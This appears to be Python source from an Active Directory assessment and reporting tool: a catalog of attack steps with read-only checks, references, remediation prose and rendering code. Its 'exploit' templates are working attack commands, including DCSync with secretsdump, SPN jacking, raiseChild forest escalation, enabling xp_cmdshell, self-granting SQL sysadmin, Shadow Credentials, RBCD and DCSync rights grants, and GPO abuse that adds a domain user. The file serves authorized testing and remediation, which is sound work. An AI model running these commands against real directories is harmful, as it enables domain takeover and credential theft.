                "title": "The Hacker Recipes: Dacl",
                "url": "https://www.thehacker.recipes/ad/movement/dacl",
            },
        ),
    },
    "privilegedgroupcontrol": {
        "verify": (
            _vw(
                (
                    "List the effective (recursive) membership of the terminal privileged group "
                    "and confirm every member belongs there. Repeat for Enterprise Admins and "
                    "BUILTIN\\Administrators."
                ),
                (
                    "Get-ADGroupMember -Identity 'Domain Admins' -Recursive |\n"
                    "  Select-Object name, objectClass, distinguishedName"
                ),
            ),
            _vl(
                "Read-only enumeration of the privileged group's membership over LDAP.",
                "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --groups 'Domain Admins'",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Membership IS the control. Confirm and, if warranted, exercise it. List the "
                    "privileged group's members (nested included)"
                ),
                "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --groups 'Domain Admins'",
            ),
            _xl(
                (
                    "As a member, control of the target follows directly (e.g. reset a password, "
                    "or DCSync the domain)"
                ),
                "impacket-secretsdump -just-dc {domain}/<user>:<password>@{dc_ip}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Bloodhound",
                "url": "https://www.thehacker.recipes/ad/recon/bloodhound",
            },
        ),
    },
    "spnjack": {
        "verify": (
            _vw(
                (
                    "Identify accounts configured for constrained delegation with protocol "
                    "transition (the SPN-jack prerequisite)"
                ),
                (
                    "Get-ADObject -LDAPFilter "
                    "'(&(msDS-AllowedToDelegateTo=*)(userAccountControl:1.2.840.113556.1.4.803:=16777216))' "
                    "-Properties msDS-AllowedToDelegateTo, servicePrincipalName |\n"
                    "  Select-Object Name, msDS-AllowedToDelegateTo"
                ),
            ),
            _vw(
                "Confirm SPN uniqueness: a duplicate SPN is the jack.",
                "setspn -Q cifs/{target_hostname}",
            ),
            _vl(
                (
                    "Read-only enumeration of constrained-delegation-with-protocol-transition "
                    "accounts."
                ),
                "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --trusted-for-delegation",
            ),
        ),
        "exploit": (
            _xl(
                "Move the delegated SPN onto the target, then S4U to it as a privileged user.",
                (
                    "bloodyAD --host {dc_ip} -d {domain} -u <user> -p <password> set object "
                    "{target_identity} servicePrincipalName -v 'cifs/{target_hostname}'\n"
                    "impacket-getST -spn cifs/{target_hostname} -impersonate Administrator -dc-ip "
                    "{dc_ip} {domain}/<delegating-account>:<password>"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Delegations",
                "url": "https://www.thehacker.recipes/ad/movement/kerberos/delegations",
            },
        ),
    },
    "crossorgtgtdelegation": {
        "verify": (
            _vw(
                (
                    "Inspect the forest trust for TGT delegation (a trust with delegation enabled "
                    "is the exposure). TGTDelegation = True on an inbound or bidirectional forest "
                    "trust is the flag."
                ),
                (
                    "Get-ADTrust -Filter * |\n"
                    "  Select-Object Name, Direction, ForestTransitive, TGTDelegation, "
                    "SIDFilteringForestAware"
                ),
            ),
            _vl(
                "Read-only enumeration of the forest trusts and their attributes.",
                (
                    "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --query "
                    "'(objectClass=trustedDomain)' 'trustAttributes trustDirection'"
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Coerce a trusting-forest DC to authenticate, capturing its forwardable TGT, "
                    "then replicate the trusting forest with it."
                ),
                (
                    "impacket-getST -u2u -impersonate 'DC$@<trusting-domain>' -spn "
                    "'host/<trusted-host>' -k -no-pass <trusted-domain>/<user>\n"
                    "impacket-secretsdump -k -no-pass -just-dc "
                    "<trusting-domain>/'DC$'@<trusting-dc>"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Trusts",
                "url": "https://www.thehacker.recipes/ad/movement/trusts",
            },
        ),
    },
    "raisechild": {
        "verify": (
            _vw(
                (
                    "Confirm the forest topology and that intra-forest trusts do not (and "
                    "structurally cannot) SID-filter: every child is inside the boundary."
                ),
                (
                    "Get-ADForest | Select-Object Name, RootDomain, Domains\n"
                    "Get-ADTrust -Filter 'IntraForest -eq $true' |\n"
                    "  Select-Object Name, Direction, SIDFilteringForestAware"
                ),
            ),
            _vl(
                "Read-only enumeration of the forest's domains and trusts.",
                (
                    "nxc ldap {dc_ip} -u <user> -p <password> -d {domain} --query "
                    "'(objectClass=trustedDomain)' 'name trustAttributes'"
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "From a compromised child (krbtgt key in hand), forge an inter-realm ticket "
                    "carrying the forest-root Enterprise Admins SID history, then replicate the "
                    "forest root."
                ),
                "impacket-raiseChild {domain}/<child_domain_admin>:<password>",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Trusts",
                "url": "https://www.thehacker.recipes/ad/movement/trusts",
            },
        ),
    },
    "mssql_token_theft_escalation": {
        "verify": (
            _vw(
                (
                    "Identify the SQL Server service account and list the members of the sysadmin "
                    "role on the instance (the escalation prerequisite)."
                ),
                (
                    "Get-CimInstance Win32_Service -ComputerName {target_hostname} |\n"
                    "  Where-Object { $_.Name -like 'MSSQL*' } |\n"
                    "  Select-Object Name, StartName\n"
                    "Invoke-Sqlcmd -ServerInstance {target_hostname} -Query \"SELECT p.name FROM "
                    "sys.server_role_members r JOIN sys.server_principals p ON r.member_principal_id = "
                    "p.principal_id WHERE r.role_principal_id = SUSER_ID('sysadmin');\""
                ),
            ),
            _vl(
                (
                    "Read-only check of MSSQL access and privilege for the account (no escalation "
                    "run)"
                ),
                (
                    "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                    "-command \"SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');\""
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "With MSSQL sysadmin, enable xp_cmdshell and confirm command execution as the "
                    "service account, then run the token-theft escalation to SYSTEM. The whoami "
                    "output names the SQL service account."
                ),
                (
                    "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                    "-command \"EXEC sp_configure 'show advanced options',1; RECONFIGURE; "
                    "EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami';\""
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Mssql",
                "url": "https://www.thehacker.recipes/ad/movement/mssql",
            },
        ),
    },
    "mssql_seimpersonate_escalation": {
        "verify": (
            _vw(
                (
                    "Identify the account the SQL Server service runs as. Windows grants service "
                    "accounts SeImpersonatePrivilege (the escalation prerequisite), and whoami "
                    "/priv run as that account on the host confirms it."
                ),
                (
                    "Get-CimInstance Win32_Service -ComputerName {target_hostname} |\n"
                    "  Where-Object { $_.Name -like 'MSSQL*' } |\n"
                    "  Select-Object Name, StartName"
                ),
            ),
            _vl(
                (
                    "Read-only check of MSSQL sysadmin membership for the account (no escalation "
                    "run)"
                ),
                (
                    "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                    "-command \"SELECT IS_SRVROLEMEMBER('sysadmin');\""
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "With MSSQL sysadmin, confirm command execution as the SQL service account "
                    "(which holds SeImpersonatePrivilege), then run the potato chain. The whoami "
                    "output shows SeImpersonatePrivilege as Enabled."
                ),
                (
                    "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                    "-command \"EXEC sp_configure 'show advanced options',1; RECONFIGURE; "
                    "EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami /priv';\""
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Mssql",
                "url": "https://www.thehacker.recipes/ad/movement/mssql",
            },
        ),
    },
    "mssql_trustworthy_db_escalation": {
        "verify": (
            _vw(
                (
                    "Find databases that are both TRUSTWORTHY and owned by a sysadmin login: the "
                    "two conditions that create the escalation."
                ),
                (
                    "Invoke-Sqlcmd -ServerInstance {target_hostname} -Query \"SELECT d.name, "
                    "d.is_trustworthy_on, sp.name AS owner FROM sys.databases d JOIN "
                    "sys.server_principals sp ON d.owner_sid = sp.sid WHERE d.is_trustworthy_on = "
                    "1 AND IS_SRVROLEMEMBER('sysadmin', sp.name) = 1;\""
                ),
            ),
            _vl(
                (
                    "Read-only query for TRUSTWORTHY databases owned by a sysadmin (no escalation "
                    "performed)"
                ),
                (
                    "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                    "-command \"SELECT name, is_trustworthy_on FROM sys.databases WHERE "
                    "is_trustworthy_on = 1;\""
                ),
            ),
        ),
        "exploit": (
            _xl(
                (
                    "In a TRUSTWORTHY database owned by a sysadmin, impersonate dbo to gain "
                    "effective server sysadmin, then add your own login to the sysadmin role. "
                    "IS_SRVROLEMEMBER returns 1 once the impersonation holds."
                ),
                (
                    "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                    "-command \"USE <trustworthy_db>; EXECUTE AS USER = 'dbo'; "
                    "SELECT IS_SRVROLEMEMBER('sysadmin'); "
                    "EXEC sp_addsrvrolemember '<your_login>','sysadmin';\""
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Mssql",
                "url": "https://www.thehacker.recipes/ad/movement/mssql",
            },
        ),
    },
    "sqladmin": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "List the members of the SQL sysadmin server role and the Windows principals "
                        "mapped to sysadmin logins."
                    ),
                    (
                        "Invoke-Sqlcmd -ServerInstance {target_hostname} -Query \"SELECT p.name, "
                        "p.type_desc FROM sys.server_role_members r JOIN sys.server_principals p ON "
                        "r.member_principal_id = p.principal_id WHERE r.role_principal_id = "
                        "SUSER_ID('sysadmin');\""
                    ),
                ),
                "remove_sql_sysadmin_role",
                "remove_sql_server_login",
                fixed_when="The cross-tier principal is no longer in the SQL sysadmin role and holds no sysadmin login.",
            ),
            _vw(
                "Confirm xp_cmdshell state.",
                (
                    "Invoke-Sqlcmd -ServerInstance {target_hostname} -Query \"SELECT name, "
                    "value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell';\""
                ),
            ),
            _for_methods(
                _vl(
                    "Read-only check of whether the account is a SQL sysadmin (no command run)",
                    (
                        "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                        "-command \"SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');\""
                    ),
                ),
                "remove_sql_sysadmin_role",
                "remove_sql_server_login",
                fixed_when="The principal is no longer a SQL Server sysadmin.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    (
                        "Confirm sysadmin, then enable and use xp_cmdshell for OS execution. "
                        "IS_SRVROLEMEMBER returns 1 for a sysadmin."
                    ),
                    (
                        "impacket-mssqlclient -k {domain}/<user>@{target_hostname} -windows-auth "
                        "-command \"SELECT IS_SRVROLEMEMBER('sysadmin'); "
                        "EXEC sp_configure 'show advanced options',1; RECONFIGURE; "
                        "EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami';\""
                    ),
                ),
                "remove_sql_sysadmin_role",
                "remove_sql_server_login",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Mssql",
                "url": "https://www.thehacker.recipes/ad/movement/mssql",
            },
        ),
    },
}


# Apply narrative overlays to the base catalog. We do this here (rather than
# retyping 99 _entry() calls) so the overlay dict stays focused on narratives.
_CATALOG_WITH_NARRATIVES: dict[str, AttackStepCatalogEntry] = {}
for _rel, _entry_obj in ATTACK_STEP_CATALOG.items():
    _overlay = _NARRATIVE_OVERLAYS.get(_rel)
    if _overlay:
        _CATALOG_WITH_NARRATIVES[_rel] = replace(
            _entry_obj,
            narrative_template=_overlay.get("long", _entry_obj.narrative_template),
            short_narrative_template=_overlay.get(
                "short", _entry_obj.short_narrative_template
            ),
            manual_command=_overlay.get("manual", _entry_obj.manual_command),
            verify_windows=_overlay.get("verify_windows", _entry_obj.verify_windows),
            verify_linux=_overlay.get("verify_linux", _entry_obj.verify_linux),
            remediation_steps=tuple(
                _overlay.get("remediation", _entry_obj.remediation_steps)
            ),
        )
    else:
        _CATALOG_WITH_NARRATIVES[_rel] = _entry_obj
ATTACK_STEP_CATALOG = _CATALOG_WITH_NARRATIVES  # type: ignore[assignment]


#: ``verification["exploit_builder"]`` value for the object-class-aware ACL abuse:
#: the exploit commands depend on the TARGET's object class (a group is abused with
#: AddMember, a user or computer with Shadow Credentials), so they are built per
#: step by :func:`_acl_abuse_exploit_items` rather than authored once.
_ACL_ABUSE_BUILDER = "acl_abuse"


def _exploit_template_items(block: Any) -> list[dict[str, Any]]:
    """The authored (unrendered) exploit commands of a structured block."""
    return normalize_verification(block)["exploit"] if isinstance(block, dict) else []


def _manual_command_items(items: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """The exploit commands the single-block ``manual_command`` form shows.

    One block is one shell, so it keeps the Linux commands when there are any
    (the by-hand chain a learner follows from a Linux box) and falls back to
    whatever platform the technique has otherwise.
    """
    linux = [item for item in items if item.get("platform") == "linux"]
    return linux or list(items)


def _derive_legacy_fields_from_verification(
    entry: AttackStepCatalogEntry,
) -> AttackStepCatalogEntry:
    """Derive the legacy verify/manual strings from an authored structured block.

    The structured ``verification`` block is the single source once authored, so
    ``verify_windows`` / ``verify_linux`` (still read by the web CTEM until its new
    panel lands) and ``manual_command`` (the didactic card and the writeup) are
    computed from it here rather than authored twice. The ACL abuse exploit is
    object-class-aware, so its derived ``manual_command`` keeps the
    ``{acl_abuse_manual}`` block placeholder the renderer expands per step.
    """
    block = entry.verification
    if not isinstance(block, dict):
        return entry
    verify = normalize_verification(block)["verify"]
    exploit_template = _exploit_template_items(block)
    manual = commands_text(_manual_command_items(exploit_template))
    if block.get("exploit_builder") == _ACL_ABUSE_BUILDER:
        manual = "\n".join(part for part in (manual, "{acl_abuse_manual}") if part)
    return replace(
        entry,
        verify_windows=legacy_text_from_items(verify, "windows"),
        verify_linux=legacy_text_from_items(verify, "linux"),
        manual_command=manual,
    )


ATTACK_STEP_CATALOG = {  # type: ignore[assignment]
    _rel: _derive_legacy_fields_from_verification(
        replace(_entry_obj, verification=_VERIFICATION_OVERLAYS[_rel])
        if _rel in _VERIFICATION_OVERLAYS
        else _entry_obj
    )
    for _rel, _entry_obj in ATTACK_STEP_CATALOG.items()
}

# ── Object state tracks ─────────────────────────────────────────────────────
# What each step leaves the object it reaches in (see the ``resulting_state``
# field). The report diagrams and the web graph draw an object's state track
# from this table alone (``adscan_core.reporting.object_state_track``), so a
# relation added here is drawn correctly with no renderer change.
#
# Every key is a DECLARATION, including the ``None`` ones: ``None`` states that
# the step moves no object through a track (an entry vector, or a self-loop that
# is a PROPERTY of the object and is drawn as a mark on it, never a stage). A
# lock test fails when an access relation (``EdgeKind.AUTH``), an access lane, an
# engine follow-up or a self-loop the engine emits is missing from this table,
# and when a declared state contradicts the entry's ``compromise_semantics``.
_RESULTING_STATE_DECLARATIONS: dict[str, str | None] = {
    # Access arrivals on a host or on a user's logon session: presence, control
    # not proven until an in-place step takes the object over. Local
    # administrator access runs code on the host; its credentials are read by
    # the next step (DumpLSA), which is what takes the host over.
    "adminto": "admin_access",
    "readlapspassword": "admin_access",
    "ntlmv1relayrbcd": "admin_access",
    # A writable GPO applied to a computer lands as local-administrator access on
    # it (the item-targeted task creates a local admin), drawn like AdminTo.
    "gpoimmediatetask": "admin_access",
    "canrdp": "session_access",
    "canpsremote": "session_access",
    "executedcom": "session_access",
    # A user's logon session on a host the route administers: reachable, and
    # taken over only by running as the user or reading their credentials.
    "hassession": "logon_session",
    # The SQL Server ladder: a login on the instance (also the linked-server hop,
    # which lands on the remote instance as the mapped login), then OS commands
    # as the service account, then SYSTEM.
    "sqlaccess": "sql_access",
    "sqladmin": "sql_access",
    "mssql_linked_server_lateral": "sql_access",
    "xp_cmdshell": "os_execution_as_service",
    "mssql_token_theft_escalation": "system",
    "mssql_seimpersonate_escalation": "system",
    # In-place takeovers of the object itself.
    "dumplsa": "credentials_read",
    "dumplsass": "credentials_read",
    "dumpsam": "credentials_read",
    "dumpdpapi": "credentials_read",
    "scheduledtask": "acting_as_session_user",
    # Declared: no track. Anonymous entry vectors and a recovered secret land
    # as the principal itself (or start a route), never as a session on it.
    "guestsession": None,
    "ldapanonymousbind": None,
    "userdescription": None,
    # Declared: properties of the object. Emitted as self-loops, but they are a
    # setting the object carries, not a step that changes its state.
    "hasshadowcredentials": None,
    "unconstraineddelegation": None,
    "allowedtodelegate": None,
    "mssql_openrowset_bulk_read": None,
}

ATTACK_STEP_CATALOG = {  # type: ignore[assignment]
    _rel: (
        replace(_entry_obj, resulting_state=_RESULTING_STATE_DECLARATIONS[_rel])
        if _rel in _RESULTING_STATE_DECLARATIONS
        else _entry_obj
    )
    for _rel, _entry_obj in ATTACK_STEP_CATALOG.items()
}

# Secondary index for punctuation-insensitive relation lookup: a PascalCase
# BloodHound relation ("MssqlLinkedServerLateral") must resolve to its snake_case
# catalog key ("mssql_linked_server_lateral"). ``get_attack_step_entry`` consults
# this after the exact lowercased lookup misses. No key collisions (locked by a
# test that asserts the stripped keys are unique).
_CATALOG_BY_LOOKUP_KEY: dict[str, AttackStepCatalogEntry] = {
    _relation_lookup_key(_key): _val for _key, _val in ATTACK_STEP_CATALOG.items()
}


def _infer_node_type(display: str) -> str:
    """Infer a node type label from a display name. Heuristic, matches renderer logic."""
    if not display:
        return "principal"
    name = display.strip()
    lower = name.lower()
    sam = name.split("@", 1)[0] if "@" in name else name
    if "admin" in lower or "da@" in lower:
        return "privileged account"
    if sam.rstrip().endswith("$"):
        return "computer"
    if "@" not in name and "." in name:
        return "domain"
    # Heuristic for groups: common SAM suffixes
    group_hints = ("admins", "operators", " users", "group")
    if any(h in lower for h in group_hints):
        return "group"
    return "user"


#: The ACL-control relations whose abuse depends on the TARGET's object class.
#: A group target is abused with AddMember; a user with a password reset / Shadow
#: Credentials / SPN; a computer with Shadow Credentials / RBCD; the domain with a
#: DCSync-rights grant. Keeping the set here (not per-overlay) keeps the class the
#: single lever every one of them selects on.
_ACL_CONTROL_RELATIONS: frozenset[str] = frozenset(
    {"genericall", "genericwrite", "writeowner", "writedacl"}
)


def _normalize_object_class(raw: str) -> str:
    """Map a graph-node ``kind`` (or objectClass) to a coarse object class.

    Returns one of ``"group"`` / ``"user"`` / ``"computer"`` / ``"domain"``, or
    ``""`` when the value is absent or unrecognised (so the caller degrades to a
    class-agnostic phrasing rather than asserting a wrong class).
    """
    low = str(raw or "").strip().lower()
    if not low:
        return ""
    if "group" in low:
        return "group"
    if "computer" in low or low.endswith("$"):
        return "computer"
    if low in {"domain", "base", "domaindns"} or "domain" == low:
        return "domain"
    if low == "gpo" or "grouppolicy" in low:
        return "gpo"
    if "user" in low or "person" in low or "msa" in low or "gmsa" in low:
        return "user"
    return ""


def _resolve_target_object_class(details: dict[str, Any], target_label: str) -> str:
    """Resolve the TARGET's object class from a step's details, most-reliable first.

    1. ``target_kind`` — the graph node's own object class, stamped by the report
       pipeline (``attack_graph_core._stamp_step_identity``). Authoritative.
    2. A group execution signal in the details (``cleanup_kind`` /
       ``cleanup_target_group``) — present when the step ADDED the owned principal
       to a group, which only happens against a group target.
    3. The display-label heuristic — trusted ONLY when it confidently identifies a
       group / computer / domain (never to assert "user", which is the default a
       misclassification would produce and the finding-B bug).
    Returns ``""`` when the class cannot be determined.
    """
    if isinstance(details, dict):
        cls = _normalize_object_class(str(details.get("target_kind") or ""))
        if cls:
            return cls
        cleanup_kind = str(details.get("cleanup_kind") or "").strip().lower()
        if "group_membership" in cleanup_kind or details.get("cleanup_target_group"):
            return "group"
    inferred = _infer_node_type(target_label)
    if inferred in {"group", "computer", "domain"}:
        return inferred
    return ""


def _typed_object_noun(cls: str, label: str) -> str:
    """The object-class NOUN for prose (``{target_type}`` / ``{source_type}``).

    Uses the authoritative class when known; otherwise falls back to the legacy
    label heuristic (which preserves the "privileged account" flourish for admin
    names and the existing behaviour on synthetic steps with no node).
    """
    if cls == "gpo":
        return _prose.GPO_OBJECT_NOUN
    if cls in {"group", "computer", "domain", "user"}:
        return cls
    return _infer_node_type(label)


def _acl_abuse_prose(cls: str, target: str) -> tuple[str, str]:
    """The object-class-aware abuse CLAUSE (long) + compact phrase (short).

    The copy lives in :mod:`attack_step_prose` (report-language aware).
    """
    return _prose.acl_abuse_prose(cls, target)


def _acl_abuse_exploit_items(cls: str) -> list[dict[str, str]]:
    """The object-class-aware ACL abuse, as structured exploit commands.

    The TARGET's object class decides the abuse: a group is abused by adding a
    controlled principal as a member, a user or computer by writing a key
    credential (Shadow Credentials) and authenticating with PKINIT, a domain
    object by granting the two replication rights. Templates: the
    ``{placeholder}`` tokens are filled per step by the command renderer, and
    the password stays a ``<password>`` token. ``manual_command`` (the didactic
    card) is derived from these, so there is one source for both.
    """
    shadow = {
        "platform": "linux",
        "audience": "pentester",
        "intro": _prose.acl_abuse_intro("shadow"),
        "command": (
            "certipy shadow auto -k -dc-host {dc_fqdn} -dc-ip {dc_ip} "
            "-u {executing_principal}@{domain} -p '<password>' -account {target_identity}"
        ),
    }
    add_member = {
        "platform": "linux",
        "audience": "pentester",
        "intro": _prose.acl_abuse_intro("add_member"),
        "command": f"{_BLOODYAD_AS_EXECUTOR} add groupMember {{target_identity}} {{executing_principal}}",
    }
    if cls == "group":
        return [add_member]
    if cls == "computer":
        return [
            shadow,
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": _prose.acl_abuse_intro("rbcd"),
                "command": f"{_BLOODYAD_AS_EXECUTOR} add rbcd {{target_identity}} {{executing_principal}}",
            },
        ]
    if cls == "domain":
        return [
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": _prose.acl_abuse_intro("dcsync"),
                "command": f"{_BLOODYAD_AS_EXECUTOR} add dcsync {{executing_principal}}",
            }
        ]
    if cls == "gpo":
        return [
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": _prose.acl_abuse_intro("gpo_task"),
                "command": (
                    "pygpoabuse '{domain}/{executing_principal}:<password>' "
                    "-gpo-id {target_identity} -command "
                    "'net user <u> <pw> /add /domain' -taskname ADscanTask "
                    "-filter-computer <one-target-computer>"
                ),
            }
        ]
    if cls == "user":
        return [
            shadow,
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": _prose.acl_abuse_intro("reset_password"),
                "command": (
                    f"{_BLOODYAD_AS_EXECUTOR} set password {{target_identity}} '<new_password>'"
                ),
            },
        ]
    # Unknown object class: both avenues, so the reader picks the one that
    # matches the target.
    return [
        {**add_member, "intro": _prose.acl_abuse_intro("unknown_group")},
        {**shadow, "intro": _prose.acl_abuse_intro("unknown_account")},
    ]


def _acl_abuse_manual_block(cls: str) -> str:
    """The object-class-aware by-hand abuse command block (a TEMPLATE).

    Derived from :func:`_acl_abuse_exploit_items` (one source for the report's
    exploit block and the didactic card): the commands only, no comment lines.
    """
    return commands_text(_acl_abuse_exploit_items(cls))


def _acl_remediation_fragments(
    cls: str, *, target: str, target_dn: str, netbios_domain: str
) -> dict[str, str]:
    """Object-class-aware REMEDIATION fragments for the ACL-control overlays.

    The remediation prose that enumerates the sub-rights a full-control / write
    ACE carries must name the ones that apply to the TARGET's object class,
    never the user/computer-only primitives when the target is a security
    GROUP, nor the group-only advice when it is a user. Returned FULLY
    substituted (a nested ``{token}`` would survive verbatim into the client
    deliverable). The copy lives in :mod:`attack_step_prose`.
    """
    return _prose.acl_remediation_fragments(
        cls, target=target, target_dn=target_dn, netbios_domain=netbios_domain
    )


#: Identifier placeholders that land in COMMAND tokens and may contain whitespace
#: (a group/object display name spliced into ``-account …`` / ``get object …``).
#: The command renderer wraps a STANDALONE occurrence of one of these in double
#: quotes when its value contains whitespace, so the command is runnable
#: (``-account "Exchange Trusted Subsystem"``). Prose renders never do this.
_COMMAND_TOKEN_QUOTE_KEYS: frozenset[str] = frozenset(
    {
        "source_identity",
        "target_identity",
        "source_samaccountname",
        "target_samaccountname",
        "source_hostname",
        "target_hostname",
        "executing_principal",
        "netbios_domain",
        "source_dn",
        "target_dn",
        "auth_user",
        "ca_name",
        "impersonated_user",
    }
)


def _quote_command_token_placeholders(tmpl: str, placeholders: dict[str, str]) -> str:
    """Wrap STANDALONE whitespace-bearing identifier tokens in the template in quotes.

    Applied to a COMMAND template BEFORE substitution: a placeholder that is a
    whitespace-delimited standalone token (preceded/followed by whitespace or the
    string boundary, e.g. ``-account {target_identity}``) whose resolved value
    contains whitespace becomes ``"{target_identity}"``, so the substituted command
    is runnable. A placeholder adjacent to a quote / pattern char (``'*{x}*'``,
    ``"{x}"``, ``{a}/{b}``, ``{a}\\{b}``) is left untouched, so an already-quoted or
    joined context is never double-quoted or corrupted. Prose is never routed here.
    """
    rendered = tmpl
    for key in _COMMAND_TOKEN_QUOTE_KEYS:
        value = placeholders.get(key, "")
        if not value or not any(ch.isspace() for ch in value):
            continue
        token = "{" + key + "}"
        if token not in rendered:
            continue
        # Zero-width boundaries: standalone iff NOT preceded/followed by a
        # non-whitespace character (start/end and whitespace both qualify).
        pattern = r"(?<![^\s])" + re.escape(token) + r"(?![^\s])"
        rendered = re.sub(pattern, '"' + token + '"', rendered)
    return rendered


#: Placeholders whose VALUE is itself a token-bearing command template (e.g. the
#: object-class-aware ``{acl_abuse_manual}`` block). These are expanded FIRST so
#: their inner identifier tokens are then quoted like any other command token.
_COMMAND_BLOCK_PLACEHOLDER_KEYS: tuple[str, ...] = ("acl_abuse_manual",)


def _substitute_command_template(tmpl: str, placeholders: dict[str, str]) -> str:
    """Substitute placeholders into a COMMAND template, quoting spaced identifiers.

    Phase A expands the block placeholders (whose value is itself a token-bearing
    template). Phase B quotes standalone whitespace-bearing identifier tokens
    (finding E) on the fully-assembled template, then substitutes every placeholder
    by literal replacement (never ``str.format`` — verify commands legitimately
    carry shell/PowerShell brace blocks ``Where-Object { ... }``).
    """
    if not tmpl:
        return ""
    rendered = tmpl
    # Phase A — inline any block placeholder so its inner tokens join the template.
    for block_key in _COMMAND_BLOCK_PLACEHOLDER_KEYS:
        token = "{" + block_key + "}"
        if token in rendered:
            rendered = rendered.replace(token, placeholders.get(block_key, ""))
    # Phase B — quote standalone spaced identifier tokens, then substitute all.
    rendered = _quote_command_token_placeholders(rendered, placeholders)
    for key, value in placeholders.items():
        rendered = rendered.replace("{" + key + "}", value)
    return rendered


def _first_share_name(details: dict[str, Any]) -> str:
    """Return the first share name the credential read came from, or ``""``."""
    for key in ("shares_list", "shares", "share"):
        value = details.get(key) if isinstance(details, dict) else None
        if isinstance(value, list):
            for item in value:
                text = str(item or "").strip()
                if text:
                    return text
        elif isinstance(value, str) and value.strip():
            return value.strip()
    return ""


def _gpp_access_clause(details: dict[str, Any], *, source: str, target: str) -> str:
    """Return the honest WHO-could-read-this clause for a GPP cpassword read.

    The GPP narrative has two truthful framings for how the SYSVOL file was
    reachable, and the wrong one is a client-facing honesty defect:

    * For a read PROVEN over an unauthenticated null/guest session
      (``notes.unauthenticated_reachable``), there were no credentials at all,
      so the clause must NOT claim a domain account was required. It states the
      severity amplifier: normally SYSVOL needs an authenticated domain user,
      but here the file sat on a share reachable with no credential, so the
      value was recovered before any authentication.
    * For the ordinary authenticated case, SYSVOL is readable by every
      authenticated domain user by design, so any domain account (here
      ``source``) can retrieve and decrypt it.

    The bind kind (null vs guest) is read from the shared ``unauthenticated_
    reach`` SSOT so the clause never hardcodes "null session" for a guest read.
    """
    return _prose.gpp_access_clause(
        unauthenticated=notes_are_unauthenticated_reachable(details),
        guest=reached_via_from_notes(details) == REACHED_VIA_GUEST_SESSION,
        share=_first_share_name(details),
        source=source,
        target=target,
    )


def _share_secret_access_clause(
    details: dict[str, Any], *, source: str, target: str
) -> str:
    """Return the honest WHO-could-read-this clause for a share-secret read.

    Mirrors :func:`_gpp_access_clause` for the generic credential-in-a-share
    technique (``PasswordInShare``): a read proven over an unauthenticated
    null/guest session carried no credential at all, so the clause must not
    understate that fact by claiming "any authenticated user" could read the
    file. The guest framing is explicit that the session was granted for an
    unknown username with a blank password mapped to the built-in Guest
    account, never a real domain credential. The null framing is explicit that
    no username was presented at all. The ordinary authenticated case keeps the
    credentialed framing, since the read genuinely required a domain account
    there.

    The bind kind (null vs guest) is read from the shared ``unauthenticated_
    reach`` SSOT so the clause never hardcodes "null session" for a guest read.
    """
    # A password recovered from a share is NOT necessarily the target account's
    # own stored secret. The common case (and Cicada's) is a shared/default
    # password sitting in the file that was then CONFIRMED against the account by
    # spraying it. Saying "the value stored for X was recovered" overstates that
    # into X's personal secret. Exposure-Validation framing: name the source (the
    # share) and the confirmation (spraying), never imply a personally-stored
    # secret. When the read was spray-confirmed, say so; otherwise the neutral
    # "authenticated as X" is true whether the secret belonged to X or merely
    # matched it.
    verified_via = str(details.get("verified_via") or "").strip().lower()
    matched_offline = verified_via == "offline_credential_match"
    sprayed = not matched_offline and (verified_via == "spraying" or bool(details.get("spray_type")))
    return _prose.share_secret_access_clause(
        unauthenticated=notes_are_unauthenticated_reachable(details),
        guest=reached_via_from_notes(details) == REACHED_VIA_GUEST_SESSION,
        share=_first_share_name(details),
        sprayed=sprayed,
        matched_offline=matched_offline,
        source=source,
        target=target,
    )


def _share_secret_rotation_bullet(target: str) -> str:
    return _prose.share_secret_rotation_bullet(target)


def _authorized_group_placeholder(netbios_domain: str) -> str:
    """Return the fill-in for the group a tightened share ACL should grant.

    Which group needs read on a share is the client's call, not ours, so the
    group half stays an obvious fill-in. The domain half is the assessed
    directory's own flat name when it is known, because
    ``Grant-SmbShareAccess -AccountName`` takes an NT-account value and a
    fabricated prefix is a command that acts on nothing: a graded kit shipped
    an invented domain and an invented file-share admins group in this very
    argument, against a directory that had neither.
    """
    flat = str(netbios_domain or "").strip()
    return f"'{flat}\\<authorized_group>'" if flat else "'<authorized_group>'"


def _share_secret_remediation_clauses(
